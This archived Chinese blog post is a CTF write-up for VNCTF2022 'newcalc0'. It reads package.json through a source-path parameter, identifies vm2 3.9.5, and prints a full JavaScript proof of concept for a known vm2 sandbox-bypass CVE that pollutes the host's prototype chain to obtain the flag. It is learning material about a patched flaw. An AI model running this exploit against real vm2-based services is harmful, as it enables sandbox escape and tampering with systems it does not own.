---
title: 【WEB】VM2沙箱逃逸
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2022/02/%E3%80%90web%E3%80%91vm2%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8
published_at: '2022-02-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- CVE
- Node
- Web
- 绕过
summary: VM2的沙箱逃逸出自VNCTF2022-WEB-newcalc0 根据hint访问package.json /…
license: 版权归原作者所有
content_hash: sha256:48f9eb89836d1e2c5e76cf693b97d028133e80cf9755bf7385de6b709cc451c3
---

> **原文标题**：【WEB】VM2沙箱逃逸
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2022/02/%E3%80%90web%E3%80%91vm2%E6%B2%99%E7%AE%B1%E9%80%83%E9%80%B8>
> **发布日期**：2022-02-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

VM2的沙箱逃逸出自VNCTF2022-WEB-newcalc0
根据hint访问package.json

```js
///source?path=/package.json
...
  "dependencies": {
    "express": "^4.17.1",
    "pm2": "^4.5.6",
    "vm2": "^3.9.5"
  }
...
```

再阅读源码，无其他位置可以注入，故寻找VM2的CVE
这里有个CVE数据库可以使用
[Snyk Vulnerability Database(https://security.snyk.io/)](/snykdb)
我们于是找到了一个VM2绕过的CVE
[Sandbox Bypass Affecting VM2 versions <3.9.6](https://security.snyk.io/vuln/SNYK-JS-VM2-2309905)
刚好VM2版本对应上了，理论存在，实践开始
由于第一个poc好像被过滤了一部分，于是直接尝试第二个

```javascript
e=1;function getRootPrototype(obj) {//e=1;直接先把module.exports=处理了
    while (obj.__proto__) {
        obj = obj.__proto__;
    }
    return obj;
}
function stack(ref, cb) {
    let stack = new Error().stack;
    stack.match(/checkReferenceRecursive/g);
}
try {
    global.temp0 = RegExp.prototype.__defineGetter__('global', () => {
        getRootPrototype(this);
        stack(this);
        return true;
    }), function functionInvocationAnalysis(r) {
        stack(r);
    }(temp0), global.temp0;
    RegExp.prototype.exec = function (str) {
        stack(arguments);
    };
} catch (e) {
    getRootPrototype(e).prototype=[1,2,3];///根据题目要求对prototype注入，一次不行，多submit几次（50+一直点就对了），总有一次能污染到原型链
    //getRootPrototype(Object).prototype=[1,2,3];/也许也可以这样原型链污染
    module.exports=Object.keys(Object.prototype);//返回目前的prototype进行回显确认
}
```

再次访问`/flag`就出了
主要是对代码的理解，要知道哪里可以对prototype进行修改以及hint:package.json的使用
2022/2/14：复现到3点多，一次不行，多submit几次！
